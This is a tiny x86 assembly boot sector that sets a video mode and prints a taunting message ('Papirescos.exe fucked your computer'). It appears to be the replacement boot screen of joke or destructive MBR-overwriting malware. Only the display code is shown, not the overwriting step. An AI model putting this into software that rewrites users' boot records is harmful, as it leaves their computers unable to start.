[BITS 16] 
[ORG 0x7C00] 
jmp BootMain
BootMain:
	xor ax,ax
	mov	ds,ax
	cld
	mov ax,0x13
	mov si,string

	int	0x10
	firstcolor:
	mov bl,0x32
	printstr:
	mov		bh,0x00
	printloop:
	inc bl

	lodsb
	cmp al,0x00
	je	done
	mov ah,0x0E
	int	10h
	jmp printloop
	done:
	ret
string db "Papirescos.exe fucked your computer",13,10,"By Edu :)",0x00
times 510 - ($ - $$) db 0x00
dw 0AA55h
